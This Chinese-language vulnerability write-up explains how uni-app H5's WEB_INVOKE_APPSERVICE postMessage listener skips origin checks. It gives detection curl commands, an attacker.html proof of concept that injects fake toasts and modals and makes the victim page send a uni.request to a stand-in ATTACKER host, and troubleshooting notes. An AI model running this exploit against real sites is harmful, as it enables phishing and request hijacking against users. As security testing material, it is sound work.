# uni-app H5 postMessage 桥无 origin 校验（WEB_INVOKE_APPSERVICE）

## 1. 漏洞本质

uni-app H5 runtime 在 `chunk-vendors.<hash>.js` 中全局注册了 message 监听，用于「H5 页面 ↔ AppService/宿主」通信：

```js
// 监听器（示例偏移 ~227248）
window.addEventListener("message", function (t) {
  isObject(t.data) && "WEB_INVOKE_APPSERVICE" === t.data.type
    && Wt.emit("onWebInvokeAppService", t.data.data, t.data.pageId)
})
// 全程未读取 t.origin / t.source

// 处理器（示例偏移 ~255936）
function o(t, e) {
  var n = t.name, r = t.arg;
  "postMessage" === n || uni[n](r)      // 直接以消息内容调用 uni API
}
// 注册：t("onWebInvokeAppService", o)
```

后果：任意 origin 的页面只要拿到受害页窗口句柄，就能以受害页身份调用**任意** `uni.*` API。

- 影响：UI 注入（伪 toast / 伪模态框 → 钓鱼、误导）、以受害页身份发起 `uni.request`（动作劫持）。
- 限制：属于客户端动作劫持，通常**不能**直接升级为脚本执行。实测 `navigateTo(javascript:/外部 URL)` 为 no-op；部分构建 `setStorageSync` / `setNavigationBarTitle` 未实现。

## 2. 前置条件

1. 目标为 uni-app H5 构建，chunk-vendors 含 `WEB_INVOKE_APPSERVICE` 分支；
2. 受害者浏览器访问攻击者控制的任意 origin 页面；
3. 攻击者页面通过 `window.open` 或 `iframe` 拿到目标窗口句柄（目标无需登录，静态 SPA 即可）；
4. 浏览器未禁用第三方窗口/弹窗。

## 3. 静态确认

```bash
# 1) 首页拿 js 引用
curl -sk --noproxy '*' 'https://TARGET/?pm=nonce' | grep -o '/static/js/[^"]*'
# 2) 在 chunk-vendors 中定位
curl -sk --noproxy '*' 'https://TARGET/static/js/chunk-vendors.<hash>.js' \
  | grep -o 'WEB_INVOKE_APPSERVICE' | head
curl -sk --noproxy '*' 'https://TARGET/static/js/chunk-vendors.<hash>.js' \
  | grep -o 'addEventListener("message"' | head
```

命中 `WEB_INVOKE_APPSERVICE` + `addEventListener("message"` 即为候选；再确认监听器体内没有 `t.origin` / `t.source` 比较。

## 4. 动态复现

### attacker.html（任意 origin，示例 http://localhost:18080）

```html
<!doctype html><meta charset="utf-8">
<iframe id="f" src="https://TARGET/?pm=x" width="900" height="700"></iframe>
<script>
const f = document.getElementById('f');
const send = (data) => f.contentWindow.postMessage(
  {type: 'WEB_INVOKE_APPSERVICE', data, pageId: 1}, '*');

// A. UI 注入：伪造 toast
send({name: 'showToast', arg: {title: 'PWNED_BY_POSTMESSAGE', icon: 'none', duration: 8000}});
// B. UI 注入：伪造模态框（钓鱼/误导）
send({name: 'showModal', arg: {title: 'PWNED_MODAL_TITLE', content: 'attacker controlled modal content'}});
// C. 以受害页身份发起请求
send({name: 'request', arg: {url: 'https://ATTACKER/beacon?from=postmessage', method: 'GET'}});
</script>
```

window.open 方式同理：

```js
var w = window.open('https://TARGET/?pm=x', 'victim');
w.postMessage({type:'WEB_INVOKE_APPSERVICE',
  data:{name:'showToast', arg:{title:'PWNED_BY_POSTMESSAGE', icon:'none', duration:8000}},
  pageId:1}, '*');
```

### 判据（任一成立即漏洞成立）

- 受害页 DOM 出现 `P.uni-simple-toast__text` 且 `document.body.innerText` 含验证者字符串；
- 受害页 DOM 出现 `STRONG.uni-modal__title` / `DIV.uni-modal__bd`，内容为验证者字符串；
- console 错误栈落在 chunk-vendors 的 `o()` 处理器（说明验证者参数进入 uni API），例如：
  `[system] Error: setStorageSync:fail parameter 'key'. Expected String with value "pwn_key,pwn_value", got Array  at Cr.o (chunk-vendors.<hash>.js:11:181928)`；
- 受害页 Network 出现验证者 URL 的请求。

headless 验证可直接用 CDP `Runtime.evaluate` 读 `document.body.innerText` 与 `querySelector('strong.uni-modal__title')`。

## 5. 常见失败原因

| 现象 | 原因 |
| --- | --- |
| 消息无反应 | 目标不是 uni-app H5 / chunk-vendors 无该分支；或消息体缺少 `type:'WEB_INVOKE_APPSERVICE'` |
| `uni.request` 报 CORS | https 页面请求 http/loopback 被 Chrome Private Network Access 拦截；换公网 https 验证者域名，或只以「Network 已发出」为判据 |
| setStorageSync 报参数错 | 该构建 API 签名不同或未实现；换 showToast/showModal 判据 |
| navigateTo 无跳转 | 该 API 对 javascript:/外部 URL 为 no-op，不能作为 XSS 判据 |
| iframe 拿不到句柄 | 目标设置了禁止被嵌入的响应头；改用 window.open |

## 6. 参考（实测环境）

- 受害页：`https://TARGET/?pm=<nonce>`，返回 200 SPA，加载 `/static/js/chunk-vendors.<hash>.js`；
- 验证者页：`python3 -m http.server 18080`；
- 浏览器：Chrome 157 headless + CDP，`--host-resolver-rules` 固定目标解析、`--no-proxy-server`。